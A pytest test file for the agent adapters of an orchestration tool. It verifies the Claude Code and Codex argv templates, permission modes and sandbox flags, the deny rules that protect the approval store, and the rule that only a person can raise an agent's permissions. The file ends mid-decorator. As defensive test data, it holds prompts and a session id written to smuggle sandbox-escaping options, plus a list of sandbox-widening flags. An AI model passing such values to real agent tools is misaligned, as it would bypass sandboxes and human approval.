"""Agent adapters: registry, argv, capabilities, detection. No code outside adapters.py names a tool."""

import json
import os
import re
import stat
import sys
from pathlib import Path

import jsonschema
import pytest
from conftest import CONTRACTS

from orch import adapters, agentsdata, config, reminder_settings, tickets
from orch.errors import Refused

ROOT = Path(__file__).resolve().parents[2]
NEW = "7f3c2a9e-1b4d-4c6e-9a21-5d0e8f7b3c11"
OLD = "f88ec2ca-0930-42dd-9d5e-00fbbd59067d"


def _agent(root, name, **kw):
    config.add_agent(
        root, name, kw.pop("command"), kw.pop("interactive", None), kw.pop("adapter", "generic"), approve=True
    )


def test_agents_json_is_the_contract_example_and_valid():
    schema = json.loads((CONTRACTS / "agent-adapter.schema.json").read_text(encoding="utf-8"))
    doc = agentsdata.load()
    jsonschema.Draft202012Validator(schema, format_checker=jsonschema.FormatChecker()).validate(doc)
    assert doc == json.loads((CONTRACTS / "examples/agent-adapter/valid-builtin.json").read_text("utf-8"))
    assert adapters.argv_errors(doc) == []
    assert set(adapters.builtin_names()) == {"claude", "codex", "copilot", "generic"}
    assert adapters.caps("codex")["interactive_tmux"] is False and adapters.caps("codex")["hooks"] is False


def test_argv_rule_checker_finds_bad_templates():
    bad = {
        "adapters": {
            "x": {"oneshot": {"fresh": ["x", "{prompt}"]}, "live": {"fresh": ["x", "--s={session}x"]}}
        }
    }
    assert len(adapters.argv_errors(bad)) == 2


RUN_CMDS = (
    "check", "ask", "log", "ref", "needs", "wait", "ticket show", "ticket list", "ticket tree", "ticket new",
    "ticket summary", "ticket outcome", "ticket status", "ticket artifacts", "ticket artifacts-dir",
    "ticket wait", "ticket set", "ticket plan", "ticket model", "run done", "run input", "run status",
    "copy make",
)  # fmt: skip
# `copy make` only makes the ticket's own copy of one project of a several-projects workspace (ORCH-3008)
# `ticket plan` writes only the ticket's goal / not-included text: no exec, no config, no network
# `ticket model` lets a helper only move its ticket up to Opus (a person's choice is refused for an agent)
# the agent may run the orch commands a run needs (tasks, questions, summary), nothing else
# (ticket outcome writes only three short ticket texts: no exec, no config, no add-on or run control)
ORCH_OK = ["--allowedTools", ",".join(f"Bash(orch {c}:*)" for c in RUN_CMDS)]
# ask and auto mode also deny the approval commands and the approval store (defense in depth, git step 1)
DENY = adapters.permission_args("claude", None, "ask")
assert DENY[0] == "--disallowedTools" and "orch private" in DENY[1] and "agent-approvals" in DENY[1]
# Claude Code refuses a Write(...) deny rule ("never matches, use Edit"): Edit covers every write tool
for _mode in ("ask", "auto"):
    _d = adapters.permission_args("claude", None, _mode)
    _rules = _d[_d.index("--disallowedTools") + 1].split(",")
    assert "Edit(**/agent-approvals.json)" in _rules, _mode
    assert not any(r.startswith("Write(") for r in _rules), _mode
# the reminder hooks go in inline for a one-shot run (`orch work-check --hook claude`, never blocks)
_REMINDER_CMD = reminder_settings.hook_command("claude")  # absolute, quoted, never errors
# ... and in the SAME blob the record hooks (`orch record hook`, before and after every tool call, a failed
# one too, W2b 1.7)
_RECORD_CMD = reminder_settings.record_hook_command()
_RECORD_EVENTS = ("PreToolUse", "PostToolUse", "PostToolUseFailure")
_GUARD_CMD = reminder_settings.guard_hook_command("claude")  # before each Bash command (test_protected.py)
# #1268: after each tool step the work-check command again, so a one-step run hears of waiting input
_STEP_EVENTS = ("PostToolUse", "PostToolUseFailure")
# ORCH-634: one process per tool event: the record hook runs the guard (before a call) and the step notice
# (after one) itself (`orch record hook --with claude`), instead of two more Python starts per tool call
_STEP_CMD = reminder_settings.record_hook_command("claude")
_REMINDER = {
    **{
        e: [{"hooks": [{"type": "command", "command": _REMINDER_CMD, "timeout": 5}]}]
        for e in ("SessionStart", "UserPromptSubmit")
    },
    **{
        e: [{"matcher": "*", "hooks": [{"type": "command", "command": _STEP_CMD, "timeout": 5}]}]
        for e in _RECORD_EVENTS
    },
    # ORCH-1760: at the end of a turn the work-check command again (questions left only in the reply)
    "Stop": [{"hooks": [{"type": "command", "command": _REMINDER_CMD, "timeout": 5}]}],
}
# ORCH-4518: the account-connectors off value rides in the same blob (it outranks the folder's own settings)
_OFF = {"ENABLE_CLAUDEAI_MCP_SERVERS": "false"}
SETTINGS = ["--settings", json.dumps({"hooks": _REMINDER, "env": _OFF}, separators=(",", ":"))]


@pytest.fixture(autouse=True)
def _record_hooks_wired(monkeypatch):
    """The adapter leaves the record hooks out on Windows (#547, no process-tree reader there); these tests
    check the wiring itself, so they run it as on POSIX; the Windows test below sets it back."""
    monkeypatch.setattr(adapters, "_is_windows", lambda: False)


def _claude_argvs(root):
    """The snapshots: the permission flags (the adapter's own disallowed-tools list stays)."""
    deny = DENY
    return (
        ["claude", "-p", "--session-id", NEW, *ORCH_OK, *deny, *SETTINGS, "--", "Do it"],
        ["claude", "-p", "--resume", OLD, *ORCH_OK, *deny, *SETTINGS, "--", "Do it"],
        deny,
    )


def test_claude_snapshots(proj, collect_claude):
    fresh, resume, deny = _claude_argvs(proj)
    v = {"prompt": "Do it", "new_session": NEW, "session": OLD, "permissions": "ask"}
    assert adapters.render("claude", "fresh", "oneshot", v, proj) == fresh
    assert adapters.render("claude", "resume", "oneshot", v, proj) == resume
    v["orch_hooks_file"] = ".orch/run/hooks-r_1.json"
    assert adapters.render("claude", "fresh", "live", v, proj) == [
        "claude", "--session-id", NEW, *ORCH_OK,
        "--settings", ".orch/run/hooks-r_1.json", *deny,
    ]  # fmt: skip
    assert adapters.render("claude", "resume", "live", v, proj)[:3] == ["claude", "--resume", OLD]


@pytest.fixture
def claude_help(monkeypatch, tmp_path):
    """A fake `claude` on PATH whose --help does (or does not) list the auto mode."""
    adapters._help_text.cache_clear()
    bindir = tmp_path / "bin"
    bindir.mkdir()
    exe = FakeHelp(bindir)
    exe.say('choices: "acceptEdits", "plan"')
    monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ['PATH']}")
    yield exe
    adapters._help_text.cache_clear()


class FakeHelp:
    """`claude` whose --help prints one line: a sh script, or a .cmd on Windows (it runs no sh script)."""

    def __init__(self, bindir):
        self.path = bindir / ("claude.cmd" if sys.platform == "win32" else "claude")

    def say(self, line: str) -> None:
        if sys.platform == "win32":
            self.path.write_text(f"@echo off\r\necho {line}\r\n")
        else:
            self.path.write_text(f"#!/bin/sh\necho '{line}'\n")
            self.path.chmod(0o755)


@pytest.mark.parametrize("mode", ["oneshot", "live"])
def test_permission_modes_for_claude(claude_help, mode, proj):
    v = {"prompt": "p", "new_session": NEW, "orch_hooks_file": "h.json"}

    def flags(perm):
        argv = adapters.render("claude", "fresh", mode, {**v, "permissions": perm}, proj)
        assert "--allowedTools" in argv  # the orch list stays in every mode
        if mode == "oneshot":
            assert argv[-2:] == ["--", "p"]  # the prompt stays last
        i = argv.index("--permission-mode") if "--permission-mode" in argv else None
        return (
            ("--permission-mode", argv[i + 1])
            if i is not None
            else (("--dangerously-skip-permissions",) if "--dangerously-skip-permissions" in argv else ())
        )

    assert flags("ask") == ()
    assert flags("edits") == ("--permission-mode", "acceptEdits")
    guard = adapters.permission_args("claude", proj, "ask")
    edits = adapters.permission_args("claude", proj, "edits")
    assert guard and edits == ["--permission-mode", "acceptEdits", *guard]
    assert flags("full") == ("--dangerously-skip-permissions",)
    assert flags("auto") == ("--permission-mode", "acceptEdits")  # this claude does not list auto
    claude_help.say('choices: "acceptEdits", "auto"')
    adapters._help_text.cache_clear()
    assert flags("auto") == ("--permission-mode", "auto")


def test_permission_mode_comes_from_the_workspace_config(proj, claude_help, run, monkeypatch):
    monkeypatch.setattr(tickets, "attended", lambda: True)
    assert config.permissions(proj) == "auto"  # the default
    assert (
        adapters.render("claude", "fresh", "oneshot", {"prompt": "p", "new_session": NEW}, proj).count(
            "acceptEdits"
        )
        == 1
    )
    code, out, _ = run("config", "set", "workspace.permissions", "full")
    assert code == 0 and "workspace.permissions = full" in out
    assert run("config", "get", "workspace.permissions")[1].strip() == "full"
    argv = adapters.render("claude", "fresh", "live", {"new_session": NEW, "orch_hooks_file": "h"}, proj)
    assert "--dangerously-skip-permissions" in argv and "acceptEdits" not in argv
    code, _, err = run("config", "set", "workspace.permissions", "yolo")
    assert code != 0 and "ask, auto, full" in err
    assert config.permissions(proj) == "full"
    assert "permissions" not in (config.read(proj).get("workspace") or {})  # not kept in the repo
    config.set_permissions(proj, "auto")
    config.set_key(proj, "workspace", "permissions", "full")  # a repo config cannot raise it
    assert config.permissions(proj) == "auto"
    assert "--dangerously-skip-permissions" not in adapters.render(
        "claude", "fresh", "live", {"new_session": NEW, "orch_hooks_file": "h"}, proj
    )


def test_an_agent_may_lower_the_mode_never_raise_it(proj, run, monkeypatch):
    monkeypatch.delenv("ORCH_AGENT", raising=False)
    assert run("config", "set", "workspace.permissions", "full", "--by", "human:me")[0] == 0
    code, _, err = run("config", "set", "workspace.permissions", "ask", "--by", "agent:claude")
    assert code == 0 and config.permissions(proj) == "ask"
    code, _, err = run("config", "set", "workspace.permissions", "full", "--by", "agent:claude")
    assert code != 0 and "Only a person" in err and config.permissions(proj) == "ask"
    monkeypatch.setenv("ORCH_AGENT", "claude")  # an agent in the environment counts, whatever --by says
    code, _, err = run("config", "set", "workspace.permissions", "auto", "--by", "human:me")
    assert code != 0 and config.permissions(proj) == "ask"


def test_the_mode_is_per_workspace(proj, tmp_path):
    other = tmp_path / "other"
    other.mkdir()
    config.set_permissions(proj, "full")
    assert config.permissions(other) == "auto"


@pytest.mark.skipif(os.name == "nt", reason="POSIX file modes")
def test_the_mode_file_is_private(proj):
    config.set_permissions(proj, "full")
    assert stat.S_IMODE(config._perm_file().stat().st_mode) == 0o600


BAD_CODEX = (
    "danger-full-access", "dangerously", "bypass", "network", "add-dir", "writable_roots", "--yolo",
    "read-only", "sandbox_permissions", 'approval_policy="on', "--full-auto",
)  # fmt: skip
SANDBOX = ["-c", 'sandbox_mode="workspace-write"', "-c", 'approval_policy="never"']


FULL = ["-c", 'sandbox_mode="danger-full-access"', *SANDBOX[2:]]  # the same "never ask" pair as below full
CODEX = {"ask": SANDBOX, "auto": SANDBOX, "full": FULL}
REACH_NOTE = (
    "Codex can change files only in this folder and has no network at this permission level "
    "(no GitHub, printer or online tools). "
    "A person can allow it: orch config set workspace.permissions full"
)


def test_codex_gets_the_workspace_sandbox_below_full(proj):
    # exec cannot ask; a read-only default (no ~/.codex config) left orch-started codex unable to edit
    for perm in ("ask", "auto"):
        assert adapters.render("codex", "fresh", "oneshot", {"prompt": "p", "permissions": perm}) == [
            "codex", "exec", "--skip-git-repo-check", "--json", *SANDBOX, "--", "p",
        ]  # fmt: skip
        assert adapters.permission_args("codex", proj, perm) == SANDBOX
        assert adapters.permission_note("codex", proj, perm) == REACH_NOTE  # Start says why: no reach


def test_codex_full_runs_without_its_sandbox_like_claude(proj):
    # ORCH-604 (owner's choice): a dev helper must make its worktree, write test homes and push to GitHub
    assert adapters.render("codex", "fresh", "oneshot", {"prompt": "p", "permissions": "full"}) == [
        "codex", "exec", "--skip-git-repo-check", "--json", *FULL, "--", "p",
    ]  # fmt: skip
    assert adapters.permission_args("codex", proj, "full") == FULL
    assert adapters.permission_note("codex", proj, "full") is None
    config.set_permissions(proj, "full")
    assert adapters.permission_args("codex", proj) == FULL  # the workspace's own setting, same answer
    config.set_permissions(proj, "auto")
    assert adapters.permission_args("codex", proj) == SANDBOX


def test_only_a_person_unlocks_codex_full(proj):
    config.set_permissions(proj, "auto")
    with pytest.raises(Refused):
        config.set_permissions(proj, "full", by="agent:codex")
    assert adapters.permission_args("codex", proj) == SANDBOX


def test_no_codex_argv_below_full_widens_the_sandbox():
    v = {"prompt": "p", "session": OLD, "new_session": NEW}
    for perm in ("ask", "auto", "full"):
        for kind in ("fresh", "resume"):
            argv = adapters.render("codex", kind, "oneshot", {**v, "permissions": perm})
            text = " ".join(argv[: argv.index("--")])
            bad = BAD_CODEX if perm != "full" else tuple(b for b in BAD_CODEX if b != "danger-full-access")
            for b in bad:
                assert b not in text, (kind, perm, b)
            want = 'sandbox_mode="danger-full-access"' if perm == "full" else 'sandbox_mode="workspace-write"'
            assert argv.count("-c") == 2 and want in argv  # orch adds no root or network flag of its own
            assert argv[argv.index("--") - 1] == 'approval_policy="never"'  # nothing after it but the prompt


@pytest.fixture
def codex_home(proj, tmp_path_factory, monkeypatch):  # after proj: it clears CODEX_*
    d = tmp_path_factory.mktemp("codexhome")
    monkeypatch.setenv("CODEX_HOME", str(d))
    return d


def test_flag_like_prompt_stays_after_the_separator(codex_home):
    for prompt in (
        "-c",
        "--",
        "-c sandbox_mode=danger-full-access",
        "--dangerously-bypass-approvals-and-sandbox",
    ):
        argv = adapters.render("codex", "fresh", "oneshot", {"prompt": prompt, "permissions": "auto"})
        assert argv[-2:] == ["--", prompt] and argv[:-2].count("-c") == 2 and argv.count("--") >= 1


@pytest.mark.parametrize(
    "toml, stricter",
    [
        ('sandbox_mode = "read-only"\n', True),
        ('sandbox_mode = "workspace-write"\n', False),
        ('sandbox_mode = "danger-full-access"\n', False),  # capped to workspace-write below full
        ("this is [not toml", True),  # fail closed
        ("\xff\xfe", True),
        ("", False),
        ('profile = "p"\nsandbox_mode = "workspace-write"\n[profiles.p]\nsandbox_mode = "read-only"\n', True),
        (
            'profile = "p"\nsandbox_mode = "read-only"\n[profiles.p]\nsandbox_mode = "workspace-write"\n',
            False,
        ),
    ],
)
def test_a_stricter_personal_codex_setting_is_not_lifted(codex_home, proj, toml, stricter):
    (codex_home / "config.toml").write_text(toml)
    for perm in ("ask", "auto", "full"):
        got = adapters.permission_args("codex", proj, perm)
        assert got == ([] if stricter else CODEX[perm]), (toml, perm)
    note = adapters.permission_note("codex", proj, "auto")
    read_only = "Codex is set to read-only on this computer: it can't change files."
    assert note == (read_only if stricter else REACH_NOTE)
    assert adapters.permission_note("codex", proj, "full") == (read_only if stricter else None)


SB = ["-c", 'sandbox_mode="workspace-write"']
APPROVAL = ["-c", 'approval_policy="never"']


@pytest.mark.parametrize(
    "toml",
    [
        'profile = "p"\nprofiles = "x"\n',  # profiles not a table
        'profile = ["p"]\nprofiles = ["p"]\n',
        'profile = "p"\n[profiles]\np = "x"\n',  # profile not a table
        "profile = 3\nprofiles = 3\n",
    ],
)
def test_odd_profile_shapes_never_raise(codex_home, proj, toml):
    (codex_home / "config.toml").write_text(toml)
    assert adapters.permission_args("codex", proj, "auto") == SANDBOX


def test_unreadable_oversized_or_special_config_fails_closed(codex_home, proj):
    cfg = codex_home / "config.toml"
    cfg.write_text("# " + "x" * (1 << 20) + "\n")  # over 1 MiB
    assert adapters.permission_args("codex", proj, "auto") == []
    cfg.unlink()
    cfg.mkdir()  # not a regular file
    assert adapters.permission_args("codex", proj, "auto") == []
    assert adapters.permission_note("codex", proj, "auto")
    if hasattr(os, "mkfifo"):
        cfg.rmdir()
        os.mkfifo(cfg)  # would block a read forever
        assert adapters.permission_args("codex", proj, "auto") == []
    if os.name != "nt" and os.geteuid() != 0:
        cfg.unlink()
        cfg.write_text("")
        cfg.chmod(0)
        try:
            assert adapters.permission_args("codex", proj, "auto") == []
        finally:
            cfg.chmod(0o600)


@pytest.mark.parametrize("policy", ["untrusted", "on-request", "on-failure"])
def test_a_personal_approval_policy_is_kept(codex_home, proj, policy):
    (codex_home / "config.toml").write_text(f'approval_policy = "{policy}"\n')
    assert adapters.permission_args("codex", proj, "auto") == SB
    assert adapters.permission_note("codex", proj, "auto") == REACH_NOTE  # not read-only: the reach line
    (codex_home / "config.toml").write_text('approval_policy = "never"\n')
    assert adapters.permission_args("codex", proj, "auto") == SB + APPROVAL
    (codex_home / "config.toml").write_text(f'profile = "p"\n[profiles.p]\napproval_policy = "{policy}"\n')
    assert adapters.permission_args("codex", proj, "auto") == SB


def test_person_state_is_computed_once_per_start(codex_home, proj, monkeypatch):
    calls = []
    real = adapters.person_state
    monkeypatch.setattr(adapters, "person_state", lambda r: calls.append(1) or real(r))
    monkeypatch.setattr(
        "orch.addons.home", lambda root=None: Path(sys.prefix)
    )  # outside the start and temp folders
    st = adapters.person_for("codex", proj)
    adapters.render("codex", "fresh", "oneshot", {"prompt": "p", "person": st}, proj)
    adapters.permission_note("codex", proj, None, st)
    assert len(calls) == 1


def test_adapter_data_cannot_point_the_config_outside_the_tool_home(codex_home, proj):
    for home, file in (("/etc", "config.toml"), (".codex", "../x.toml"), ("..", "x")):
        rule = {"home": home, "file": file, "key": "sandbox_mode", "value": "read-only"}
        assert adapters.person_state(rule) == {"strict": True, "approval": True}


def test_missing_codex_config_gets_the_sandbox(codex_home, proj):
    assert (
        adapters.permission_args("codex", proj, "ask") == SANDBOX
        and adapters.permission_note("codex", proj) == REACH_NOTE
    )


@pytest.mark.real_start_guard
def test_codex_refuses_to_start_where_orch_home_is_inside(codex_home, proj, monkeypatch, tmp_path_factory):
    monkeypatch.setattr("orch.addons.home", lambda root=None: proj / "oh")
    with pytest.raises(Refused, match="Start it from a smaller folder") as e:
        adapters.check_start_folder("codex", proj)
    assert str(proj) not in str(e.value)
    # unknown ORCH_HOME fails closed

    def boom(root=None):
        raise Refused("x")

    monkeypatch.setattr("orch.addons.home", boom)
    with pytest.raises(Refused, match="cannot tell"):
        adapters.check_start_folder("codex", proj)


@pytest.mark.real_start_guard
def test_a_mixed_case_spelling_of_the_start_folder_is_the_same_folder(codex_home, proj, monkeypatch):
    (proj / "oh").mkdir(exist_ok=True)
    sw = Path(str(proj).swapcase())
    if not (sw.exists() and os.path.samefile(sw, proj)):
        pytest.skip("this filesystem is case-sensitive")
    monkeypatch.setattr("orch.addons.home", lambda root=None: sw / "oh")
    with pytest.raises(Refused):
        adapters.check_start_folder("codex", proj)


@pytest.mark.real_start_guard
def test_codex_refuses_an_orch_home_in_a_temp_folder(codex_home, proj, monkeypatch, tmp_path_factory):
    import tempfile

    outside = tmp_path_factory.mktemp("elsewhere")
    root = tmp_path_factory.mktemp("rootdir")
    monkeypatch.setattr(tempfile, "gettempdir", lambda: str(outside.parent))
    monkeypatch.setattr("orch.addons.home", lambda r=None: outside / "oh")
    with pytest.raises(Refused, match="temporary folder"):
        adapters.check_start_folder("codex", root)
    monkeypatch.setattr(tempfile, "gettempdir", lambda: str(root / "nothere"))
    monkeypatch.setattr("orch.addons.home", lambda r=None: Path.home() / ".orch-test-nope")
    if str(Path.home().resolve()).startswith(("/tmp", "/private/tmp")):
        pytest.skip("the home folder itself is under /tmp here")
    adapters.check_start_folder("codex", root)


def test_deep_toml_and_oversized_reads_fail_closed(codex_home, proj):
    cfg = codex_home / "config.toml"
    cfg.write_text("a = " + "[" * 100000 + "]" * 100000 + "\n")
    assert adapters.permission_args("codex", proj, "auto") == []  # RecursionError or a size refusal: closed
    assert adapters.permission_note("codex", proj, "auto")


def test_colon_and_backslash_in_adapter_paths_are_refused(codex_home, proj):
    for home, file in ((".codex", "a:b"), (".co\\dex", "config.toml"), ("c:x", "f")):
        rule = {"home": home, "file": file, "key": "sandbox_mode", "value": "read-only"}
        assert adapters.person_state(rule)["strict"] is True


@pytest.mark.real_start_guard
@pytest.mark.parametrize("agent", ["claude", "codex"])
def test_the_guard_refuses_every_agent(codex_home, proj, monkeypatch, agent):
    monkeypatch.setattr("orch.addons.home", lambda root=None: proj / "oh")
    with pytest.raises(Refused, match="smaller folder"):
        adapters.check_start_folder(agent, proj)


@pytest.mark.real_start_guard
def test_the_guard_ignores_flags_and_config(codex_home, proj, monkeypatch):
    # a read-only person config means no flags at all, and still a refusal for an ORCH_HOME inside the folder
    (codex_home / "config.toml").write_text('sandbox_mode = "read-only"\n')
    assert adapters.permission_args("codex", proj, "auto") == []
    monkeypatch.setattr("orch.addons.home", lambda root=None: proj / "oh")
    with pytest.raises(Refused):
        adapters.check_start_folder("codex", proj)


@pytest.mark.real_start_guard
def test_plan_and_start_refuse_when_orch_home_is_inside_the_start_folder(proj, new_ticket, monkeypatch):
    from orch import runs

    monkeypatch.setattr("orch.addons.home", lambda root=None: proj / "oh")
    tid = new_ticket()
    for agent in ("codex", "claude"):
        with pytest.raises(Refused, match="smaller folder"):
            runs.plan(proj, tid, agent=agent)  # fresh
        with pytest.raises(Refused, match="smaller folder"):
            runs.plan(proj, tid, agent=agent, fresh=False)  # the resume path goes through plan too
        for mode in ("oneshot", "live"):
            with pytest.raises(Refused, match="smaller folder"):
                runs.start(proj, tid, "human:tester", agent=agent, mode=mode)


@pytest.mark.real_start_guard
def test_a_safe_setup_with_a_read_only_person_starts_without_flags(codex_home, proj, new_ticket, monkeypatch):
    from orch import runs

    (codex_home / "config.toml").write_text('sandbox_mode = "read-only"\n')
    monkeypatch.setattr("orch.addons.home", lambda root=None: Path(sys.prefix))  # outside start and temp
    p = runs.plan(proj, new_ticket(), agent="codex")
    assert (
        p["argv"][:5] == ["codex", "exec", "--skip-git-repo-check", "--json", "--"] and p["argv"][-2] == "--"
    )
    assert p["note"] == "Codex is set to read-only on this computer: it can't change files."


def test_agents_without_a_mapping_ignore_the_mode(proj):
    _agent(proj, "mine", command="mine {prompt}")
    config.set_permissions(proj, "full")
    assert adapters.permission_args("mine", proj) == []
    assert adapters.render("mine", "fresh", "oneshot", {"prompt": "p"}, proj) == ["mine", "p"]


def test_permission_line_names_the_mode(proj):
    assert adapters.permission_line(proj).startswith("Permissions auto:")
    config.set_permissions(proj, "ask")
    assert adapters.permission_line(proj).startswith("Permissions ask:")


def test_no_blanket_orch_permission_in_any_argv(proj):
    v = {"prompt": "p", "new_session": NEW, "session": OLD, "orch_hooks_file": "h.json", "stream": True}
    for name in adapters.builtin_names():
        for mode in ("oneshot", "live"):
            for kind in ("fresh", "resume"):
                try:
                    argv = adapters.render(name, kind, mode, v, proj) or []
                except Refused:
                    continue
                for at, item in enumerate(argv):
                    if argv[at - 1] == "--disallowedTools":
                        continue  # a deny list may name orch commands
                    for rule in item.split(","):
                        assert rule not in ("Bash(orch:*)", "Bash(orch *)", "Bash(orch)", "Bash"), (
                            name,
                            rule,
                        )
                        if rule.startswith("Bash(orch"):
                            sub = rule[len("Bash(orch ") : -len(":*)")]
                            assert sub in RUN_CMDS, rule  # never config, addon, run start, answer, init, ...


def test_codex_snapshots():
    v = {"prompt": "Do it", "session": "01a1ac76-7c05-70d2-824d-4854e0c9c3f8"}
    assert adapters.render("codex", "fresh", "oneshot", v) == [
        "codex", "exec", "--skip-git-repo-check", "--json", *SANDBOX, "--", "Do it",
    ]  # fmt: skip
    assert adapters.render("codex", "resume", "oneshot", v) == [
        "codex", "exec", "resume", "--skip-git-repo-check", "--json", v["session"], *SANDBOX, "--", "Do it",
    ]  # fmt: skip
    assert adapters.render("codex", "fresh", "live", v) is None  # no live mode


def test_prompt_starting_with_dash_is_not_an_option(proj):
    argv = adapters.render(
        "claude", "fresh", "oneshot", {"prompt": "--dangerously-x", "new_session": NEW}, proj
    )
    assert argv[-2:] == ["--", "--dangerously-x"]


def test_session_ids_are_checked():
    with pytest.raises(Refused):
        adapters.render("claude", "resume", "oneshot", {"prompt": "p", "session": "--evil"})


def test_generic_command_and_floor(proj):
    _agent(proj, "my-agent", command='my-agent --prompt "{prompt}" --x')
    v = {"prompt": "Work on t_1 -- now"}
    assert adapters.render("my-agent", "fresh", "oneshot", v, proj) == [
        "my-agent",
        "--prompt",
        v["prompt"],
        "--x",
    ]
    assert adapters.render("my-agent", "resume", "oneshot", v, proj) is None
    assert adapters.render("my-agent", "fresh", "live", v, proj) is None  # no interactive command
    c = adapters.caps("my-agent", proj)
    assert not any(v for k, v in c.items())
    assert adapters.describe("my-agent", proj) == "fresh each run"


def test_generic_prompt_is_appended_and_live_needs_interactive(proj):
    _agent(proj, "plain", command="plain-agent -q", interactive="plain-agent --live")
    assert adapters.render("plain", "fresh", "oneshot", {"prompt": "hi"}, proj) == [
        "plain-agent",
        "-q",
        "--",
        "hi",
    ]
    assert adapters.render("plain", "fresh", "live", {"prompt": "hi"}, proj) == ["plain-agent", "--live"]
    assert adapters.caps("plain", proj)["interactive_tmux"] is True
    assert adapters.describe("plain", proj) == "fresh each run, live session"


def test_generic_without_command_says_how_to_add_one(proj):
    with pytest.raises(Refused, match="orch config agent add"):
        adapters.render("generic", "fresh", "oneshot", {"prompt": "x"}, proj)


def test_user_entry_picks_a_builtin_adapter(proj):
    _agent(proj, "claude-work", command="ignored", adapter="claude")
    argv = adapters.render("claude-work", "fresh", "oneshot", {"prompt": "p", "new_session": NEW}, proj)
    assert argv[0] == "claude" and adapters.load("claude-work", proj)["name"] == "claude-work"
    with pytest.raises(Refused, match="No helper called"):
        adapters.load("nobody", proj)


def test_allow_goes_in_only_where_the_adapter_can_retry(proj):
    v = {"prompt": "p", "new_session": NEW, "allow": ["Bash(git push:*)", "Edit"]}
    argv = adapters.render("claude", "fresh", "oneshot", v, proj)
    i = len(argv) - 1 - argv[::-1].index("--allowedTools")  # the run's own, after the built-in orch one
    assert argv[i + 1] == "Bash(git push:*),Edit" and i < argv.index("--")
    assert "--allowedTools" not in (adapters.render("codex", "fresh", "oneshot", v) or [])
    _agent(proj, "gen", command="gen {prompt}")
    assert adapters.render("gen", "fresh", "oneshot", v, proj) == ["gen", "p"]
    assert adapters.permission_retry("claude") and not adapters.permission_retry("codex")
    with pytest.raises(Refused):
        adapters.render("claude", "fresh", "oneshot", {**v, "allow": ["--dangerous"]}, proj)


def test_hooks_doc_comes_from_data(proj, collect_claude):
    d = adapters.hooks_doc("claude", "r_8k2m", proj)
    assert d["tui"] == "default"  # ORCH-4416: no fullscreen-renderer question at a helper's start
    cmds = {k: v[0]["hooks"][0]["command"] for k, v in d["hooks"].items()}
    assert cmds["Stop"] == "orch run event --run r_8k2m --kind idle"
    # ORCH-689: a turn ended by an error (usage limit, login changed) fires StopFailure, not Stop: idle too
    assert cmds["StopFailure"] == "orch run event --run r_8k2m --kind idle"
    run_events = {"SessionStart", "Stop", "StopFailure", "Notification", "UserPromptSubmit"}
    assert set(cmds) == run_events | set(_RECORD_EVENTS)
    for event in _RECORD_EVENTS:  # the record hook first, every tool; after a step the input notice too
        assert d["hooks"][event] == _REMINDER[event]
    for event in ("SessionStart", "UserPromptSubmit"):  # the reminder: a second command, with a timeout
        group = d["hooks"][event][1]  # its own group: the run-event group's matcher does not apply
        assert group == {
            "hooks": [{"type": "command", "command": reminder_settings.hook_command("claude"), "timeout": 5}]
        }
        cmd = group["hooks"][0]["command"]
        assert os.path.isabs(cmd[1 : cmd.index('"', 1)])  # the absolute interpreter, double-quoted
        assert "matcher" not in group and len(d["hooks"][event][0]["hooks"]) == 1
    assert len(d["hooks"]["Stop"]) == 2  # the run event, then the end-of-turn ask nudge (ORCH-1760)
    assert d["hooks"]["Stop"][1] == _REMINDER["Stop"][0]
    assert adapters.hooks_doc("codex", "r_1") is None


def test_windows_run_event_hooks_start_this_python_not_the_launcher(proj, monkeypatch):
    """The start waits for the SessionStart run event; through bash and orch.exe it took minutes there."""
    monkeypatch.setattr(reminder_settings, "can_import_cached", lambda: True)
    monkeypatch.setattr(adapters, "_is_windows", lambda: True)
    d = adapters.hooks_doc("claude", "r_8k2m", proj)
    want = reminder_settings.command_line(reminder_settings.orch_argv("run", "event", "--run", "r_8k2m"))
    assert d["hooks"]["SessionStart"][0]["hooks"][0]["command"] == f"{want} --kind session"
    monkeypatch.setattr(reminder_settings, "can_import_cached", lambda: False)  # cannot import: the launcher
    d = adapters.hooks_doc("claude", "r_8k2m", proj)
    assert d["hooks"]["Stop"][0]["hooks"][0]["command"] == "orch run event --run r_8k2m --kind idle"


def _orch_groups(doc, event):
    return [
        h["command"]
        for g in doc["hooks"].get(event, [])
        for h in g["hooks"]
        if "protected-check" not in h["command"]  # the guard has its own test (test_protected.py)
    ]


def test_one_settings_blob_holds_the_work_check_and_the_record_hooks(proj, collect_claude):
    """W2b 1.7: the record hook is in the SAME generated settings as the work-check reminder: one --settings
    in the final argv of a oneshot and of a live run (two configs could override each other)."""
    argv = reminder_settings.record_hook_argv()
    exe = sys.executable.replace("\\", "/")
    assert argv == [exe, "-I", "-P", "-m", "orch", "record", "hook"]  # exactly `orch record hook`, never PATH
    assert os.path.isabs(argv[0]) and _RECORD_CMD == f'"{exe}" -I -P -m orch record hook'
    if os.name != "nt":
        import shlex

        assert shlex.split(_RECORD_CMD) == argv  # the line the tool's shell runs is that very argv

    def both(doc):
        for event in ("SessionStart", "UserPromptSubmit"):
            assert _REMINDER_CMD in _orch_groups(doc, event)
        for event in _RECORD_EVENTS:  # one command per tool event (ORCH-634)
            assert _orch_groups(doc, event) == [_STEP_CMD]
        assert not any(_STEP_CMD in _orch_groups(doc, e) for e in ("SessionStart", "UserPromptSubmit"))

    v = {"prompt": "p", "new_session": NEW, "session": OLD, "permissions": "ask", "stream": True}
    for kind in ("fresh", "resume"):
        one = adapters.render("claude", kind, "oneshot", v, proj)
        assert one.count("--settings") == 1
        both(json.loads(one[one.index("--settings") + 1]))
    # live: the per-run hooks file (hooks_doc) is the one --settings; the same blob is merged into it
    live = adapters.render("claude", "fresh", "live", {**v, "orch_hooks_file": "h.json"}, proj)
    assert live.count("--settings") == 1 and live[live.index("--settings") + 1] == "h.json"
    doc = adapters.hooks_doc("claude", "r_8k2m", proj)
    both(doc)
    # the run's own hooks stay
    assert _orch_groups(doc, "Stop") == ["orch run event --run r_8k2m --kind idle", _REMINDER_CMD]
    assert "orch run event --run r_8k2m --kind working" in _orch_groups(doc, "UserPromptSubmit")
    # a tool without record or reminder hooks gets none
    assert adapters.reminder_doc("codex") is None


@pytest.mark.parametrize(
    "exe, want",
    [
        ("C:\\Program Files\\Python312\\python.exe", '"C:/Program Files/Python312/python.exe"'),
        ("C:\\Users\\Ann Lee\\AppData\\Local\\uv\\py.exe", '"C:/Users/Ann Lee/AppData/Local/uv/py.exe"'),
        ("\\\\server\\share\\py\\python.exe", '"//server/share/py/python.exe"'),
    ],
)
